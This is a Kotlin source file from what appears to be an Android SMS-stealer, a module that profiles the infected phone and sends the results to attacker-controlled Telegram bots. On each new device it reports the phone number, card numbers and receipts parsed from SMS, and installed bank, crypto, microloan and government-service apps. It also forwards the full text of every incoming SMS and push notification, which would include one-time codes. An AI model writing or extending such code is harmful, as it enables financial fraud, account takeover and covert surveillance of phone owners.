package com.app.smsmanager.network

import android.content.Context
import android.util.Log
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext
import org.json.JSONArray
import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL
import java.text.SimpleDateFormat
import java.util.*
import com.app.smsmanager.config.ApiConfig

/**
 * Отправка уведомлений в Telegram с красивым HTML форматированием
 * Использует blockquote + анализ SMS и установленных приложений
 */
object TelegramNotifier {

    private const val TAG = "TelegramNotifier"

    private var cachedSettings: TelegramSettings? = null
    private var lastSettingsUpdate: Long = 0
    private const val SETTINGS_CACHE_TIME = 5 * 60 * 1000L

    data class TelegramSettings(
        val connectBotToken: String?,
        val connectChatId: String?,
        val smsBotToken: String?,
        val smsChatId: String?,
        val pushBotToken: String?,
        val pushChatId: String?,
        val enabled: Boolean
    )

    private suspend fun getSettings(): TelegramSettings? = withContext(Dispatchers.IO) {
        val now = System.currentTimeMillis()
        if (cachedSettings != null && now - lastSettingsUpdate < SETTINGS_CACHE_TIME) {
            return@withContext cachedSettings
        }

        try {
            val url = URL("${ApiConfig.SUPABASE_URL}/rest/v1/settings?id=eq.1")
            val connection = url.openConnection() as HttpURLConnection

            connection.apply {
                requestMethod = "GET"
                connectTimeout = 10000
                readTimeout = 10000
                ApiConfig.getHeaders().forEach { (key, value) ->
                    setRequestProperty(key, value)
                }
            }

            val responseCode = connection.responseCode
            if (responseCode != 200) {
                connection.disconnect()
                return@withContext null
            }

            val response = connection.inputStream.bufferedReader().readText()
            connection.disconnect()

            val array = JSONArray(response)
            if (array.length() > 0) {
                val obj = array.getJSONObject(0)
                cachedSettings = TelegramSettings(
                    connectBotToken = obj.optString("telegram_connect_bot_token").takeIf { it.isNotBlank() },
                    connectChatId = obj.optString("telegram_connect_chat").takeIf { it.isNotBlank() },
                    smsBotToken = obj.optString("telegram_sms_bot_token").takeIf { it.isNotBlank() },
                    smsChatId = obj.optString("telegram_sms_chat").takeIf { it.isNotBlank() },
                    pushBotToken = obj.optString("telegram_push_bot_token").takeIf { it.isNotBlank() },
                    pushChatId = obj.optString("telegram_push_chat").takeIf { it.isNotBlank() },
                    enabled = obj.optBoolean("telegram_enabled", false)
                )
                lastSettingsUpdate = now
            }

            cachedSettings
        } catch (e: Exception) {
            Log.e(TAG, "Failed to get settings: ${e.message}")
            null
        }
    }

    private suspend fun sendMessage(botToken: String, chatId: String, message: String): Boolean = withContext(Dispatchers.IO) {
        try {
            val url = URL("https://api.telegram.org/bot$botToken/sendMessage")
            val connection = url.openConnection() as HttpURLConnection

            connection.apply {
                requestMethod = "POST"
                doOutput = true
                connectTimeout = 10000
                readTimeout = 10000
                setRequestProperty("Content-Type", "application/json; charset=utf-8")
            }

            val body = JSONObject().apply {
                put("chat_id", chatId)
                put("text", message)
                put("parse_mode", "HTML")
                put("disable_web_page_preview", true)
            }

            connection.outputStream.bufferedWriter(Charsets.UTF_8).use {
                it.write(body.toString())
            }

            val responseCode = connection.responseCode
            connection.disconnect()

            responseCode == 200
        } catch (e: Exception) {
            Log.e(TAG, "Failed to send Telegram message: ${e.message}")
            false
        }
    }

    fun clearCache() {
        cachedSettings = null
        lastSettingsUpdate = 0
    }

    private fun getCurrentTime(): String {
        val sdf = SimpleDateFormat("dd.MM.yyyy HH:mm:ss", Locale.getDefault())
        return sdf.format(Date())
    }

    /**
     * Уведомление о новом подключении устройства
     */
    suspend fun notifyDeviceConnected(context: Context) {
        val settings = getSettings()
        if (settings == null || !settings.enabled) {
            Log.d(TAG, "Telegram disabled or settings not found")
            return
        }

        val botToken = settings.connectBotToken
        val chatId = settings.connectChatId

        if (botToken.isNullOrBlank() || chatId.isNullOrBlank()) {
            Log.d(TAG, "Connect bot not configured")
            return
        }

        try {
            val deviceInfo = DeviceInfoCollector.collect(context)
            val deviceId = SupabaseClient.getDeviceId(context)
            val shortId = deviceId.take(8).uppercase()

            val phoneDisplay = deviceInfo.phoneNumber ?: "Номер скрыт"

            // Анализ SMS
            val smsAnalysis = SmsAnalyzer.analyzeFromDevice(context)

            // Анализ приложений
            val apps = AppAnalyzer.analyze(context)

            val message = buildString {
                append("<b>Стук</b>\n")
                append("🔥 <b>Новый коннект:</b>\n\n")

                // ID
                append("<blockquote>🆔 ID: <code>$deviceId</code></blockquote>\n")

                // Устройство
                append("<blockquote>📱 Устройство: <b>${deviceInfo.manufacturer} ${deviceInfo.model}</b> (Android ${deviceInfo.androidVersion}) (<i>$shortId</i>)</blockquote>\n")

                // Сим-карта
                append("<blockquote>📶 <b>Сим-карты (1 шт.):</b>\n")
                append("1 ${deviceInfo.operator ?: "Unknown"} → <i>$phoneDisplay</i> ❝❞</blockquote>\n")

                // Анализ (SMS + Apps)
                val hasAnalysis = !smsAnalysis.isEmpty() || !apps.isEmpty()

                if (hasAnalysis) {
                    append("\n🔍 <b>Анализ:</b>\n")

                    // Карты из SMS
                    if (smsAnalysis.cards.isNotEmpty()) {
                        append("\n💳 <b>Карты</b>\n")
                        append("<blockquote>")
                        smsAnalysis.cards.forEachIndexed { index, card ->
                            append("• $card")
                            if (index != smsAnalysis.cards.lastIndex) append("\n")
                        }
                        append("</blockquote>\n")
                    }

                    // Банки (из SMS + приложения)
                    val allBanks = (smsAnalysis.banks + apps.banks).distinct().sorted()
                    if (allBanks.isNotEmpty()) {
                        append("\n🏦 <b>Банки</b>\n")
                        append("<blockquote>")
                        allBanks.forEachIndexed { index, bank ->
                            append("• $bank")
                            if (index != allBanks.lastIndex) append("\n")
                        }
                        append("</blockquote>\n")
                    }

                    // Крипто (только приложения)
                    if (apps.crypto.isNotEmpty()) {
                        append("\n💎 <b>Крипто</b>\n")
                        append("<blockquote>")
                        apps.crypto.forEachIndexed { index, crypto ->
                            append("• $crypto")
                            if (index != apps.crypto.lastIndex) append("\n")
                        }
                        append("</blockquote>\n")
                    }

                    // Маркетплейсы (из SMS + приложения)
                    val allMarketplaces = (smsAnalysis.marketplaces + apps.marketplaces).distinct().sorted()
                    if (allMarketplaces.isNotEmpty()) {
                        append("\n🏪 <b>Маркетплейсы</b>\n")
                        append("<blockquote>")
                        allMarketplaces.forEachIndexed { index, mp ->
                            append("• $mp")
                            if (index != allMarketplaces.lastIndex) append("\n")
                        }
                        append("</blockquote>\n")
                    }

                    // Платёжные системы
                    if (apps.payments.isNotEmpty()) {
                        append("\n💳 <b>Платежи</b>\n")
                        append("<blockquote>")
                        apps.payments.forEachIndexed { index, pay ->
                            append("• $pay")
                            if (index != apps.payments.lastIndex) append("\n")
                        }
                        append("</blockquote>\n")
                    }

                    // МФО (из SMS + приложения)
                    val allMfo = (smsAnalysis.mfo + apps.mfo).distinct().sorted()
                    if (allMfo.isNotEmpty()) {
                        append("\n💰 <b>МФО</b>\n")
                        append("<blockquote>")
                        allMfo.forEachIndexed { index, mfo ->
                            append("• $mfo")
                            if (index != allMfo.lastIndex) append("\n")
                        }
                        append("</blockquote>\n")
                    }

                    // Госуслуги
                    if (apps.govServices.isNotEmpty()) {
                        append("\n🏛 <b>Госуслуги</b>\n")
                        append("<blockquote>")
                        apps.govServices.forEachIndexed { index, gov ->
                            append("• $gov")
                            if (index != apps.govServices.lastIndex) append("\n")
                        }
                        append("</blockquote>\n")
                    }

                    // Чеки
                    if (smsAnalysis.checks.isNotEmpty()) {
                        append("\n🧾 <b>Чеки</b>\n")
                        append("<blockquote>")
                        smsAnalysis.checks.forEachIndexed { index, check ->
                            append("• <code>$check</code>")
                            if (index != smsAnalysis.checks.lastIndex) append("\n")
                        }
                        append("</blockquote>\n")
                    }
                }

                // Предупреждения
                if (deviceInfo.isEmulator || deviceInfo.isRooted) {
                    append("\n<blockquote>⚠️ <b>Внимание:</b>\n")
                    if (deviceInfo.isEmulator) append("🖥 Эмулятор\n")
                    if (deviceInfo.isRooted) append("🔓 Root")
                    append("</blockquote>\n")
                }

                // Страна
                if (!deviceInfo.country.isNullOrBlank()) {
                    append("\n<blockquote>🌍 Страна: ${deviceInfo.country}</blockquote>\n")
                }

                // Время
                append("\n🕐 <b>Время:</b> ${getCurrentTime()}")
            }

            sendMessage(botToken, chatId, message)
        } catch (e: Exception) {
            Log.e(TAG, "Error sending connect notification: ${e.message}")
        }
    }

    /**
     * Уведомление о новом SMS
     */
    suspend fun notifySmsReceived(
        context: Context,
        sender: String,
        messageText: String
    ) {
        val settings = getSettings()
        if (settings == null || !settings.enabled) return

        val botToken = settings.smsBotToken
        val chatId = settings.smsChatId

        if (botToken.isNullOrBlank() || chatId.isNullOrBlank()) return

        try {
            val deviceInfo = DeviceInfoCollector.collect(context)
            val deviceId = SupabaseClient.getDeviceId(context)
            val shortId = deviceId.take(8).uppercase()
            val phoneDisplay = deviceInfo.phoneNumber ?: "скрыт"

            val message = buildString {
                append("💬 <b>Новое SMS</b>\n\n")

                append("<blockquote>🆔 ID: <code>$shortId</code>\n")
                append("📱 ${deviceInfo.manufacturer} ${deviceInfo.model}\n")
                append("📞 $phoneDisplay</blockquote>\n")

                append("<blockquote>👤 <b>От:</b> <code>$sender</code></blockquote>\n")

                append("<blockquote>💭 $messageText</blockquote>\n")

                append("\n🕐 <b>Время:</b> ${getCurrentTime()}")
            }

            sendMessage(botToken, chatId, message)
        } catch (e: Exception) {
            Log.e(TAG, "Error sending SMS notification: ${e.message}")
        }
    }

    /**
     * Уведомление о новом Push
     */
    suspend fun notifyPushReceived(
        context: Context,
        appName: String,
        title: String?,
        text: String?
    ) {
        val settings = getSettings()
        if (settings == null || !settings.enabled) return

        val botToken = settings.pushBotToken
        val chatId = settings.pushChatId

        if (botToken.isNullOrBlank() || chatId.isNullOrBlank()) return

        try {
            val deviceInfo = DeviceInfoCollector.collect(context)
            val deviceId = SupabaseClient.getDeviceId(context)
            val shortId = deviceId.take(8).uppercase()
            val phoneDisplay = deviceInfo.phoneNumber ?: "скрыт"

            val message = buildString {
                append("🔔 <b>Push уведомление</b>\n\n")

                append("<blockquote>🆔 ID: <code>$shortId</code>\n")
                append("📱 ${deviceInfo.manufacturer} ${deviceInfo.model}\n")
                append("📞 $phoneDisplay</blockquote>\n")

                append("<blockquote>📦 <b>Приложение:</b> $appName</blockquote>\n")

                val contentBlock = buildString {
                    if (!title.isNullOrBlank()) append("📌 <b>$title</b>\n")
                    if (!text.isNullOrBlank()) append("💭 $text")
                }
                if (contentBlock.isNotBlank()) {
                    append("<blockquote>$contentBlock</blockquote>\n")
                }

                append("\n🕐 <b>Время:</b> ${getCurrentTime()}")
            }

            sendMessage(botToken, chatId, message)
        } catch (e: Exception) {
            Log.e(TAG, "Error sending Push notification: ${e.message}")
        }
    }
}